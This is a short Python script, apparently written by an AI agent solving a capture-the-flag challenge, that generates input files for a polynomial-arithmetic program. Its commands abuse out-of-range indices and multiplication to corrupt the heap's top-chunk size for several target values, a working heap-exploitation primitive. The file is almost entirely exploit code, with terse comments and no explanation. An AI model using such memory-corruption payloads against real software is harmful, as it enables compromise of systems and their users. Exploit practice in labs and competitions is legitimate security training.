#!/usr/bin/env python3
from pathlib import Path

MOD = 0x88000001
OLD_TOP = 0x1fcf1

def inv(x):
    return pow(x, -1, MOD)

def build(target):
    c = (target * inv(OLD_TOP)) % MOD
    out = []
    def add_poly(idx, deg, coeff):
        out.extend(["1", str(idx), str(deg)])
        for i in range(deg + 1):
            out.append(str(coeff if i == 0 else 0))
    def mul(a, b):
        out.extend(["2", str(a), str(b)])

    add_poly(0, 15, 1)
    add_poly(2, 16, 1)
    for _ in range(14):
        mul(2, 0)          # len(idx0)=0xf0
    add_poly(1, 0, c)      # constant multiplier to set top size to target
    for idx in [3, 4, 5, 6]:
        add_poly(idx, 0, 1)
    mul(0, 253)            # ptr253 low byte -> 0xf0, points into its chunk
    mul(1, 253)            # scale top size
    add_poly(7, 0, 1)      # next malloc after corrupted top
    add_poly(8, 0, 1)
    out.append("5")
    return c, "\n".join(out) + "\n"

for target in [0x211, 0x421, 0x1001, 0x20001]:
    c, data = build(target)
    path = Path(f"/work/solve/attempt-codex-01/top_size_{target:x}.in")
    path.write_text(data)
    print(f"target={target:#x} multiplier={c:#x} input={path}")
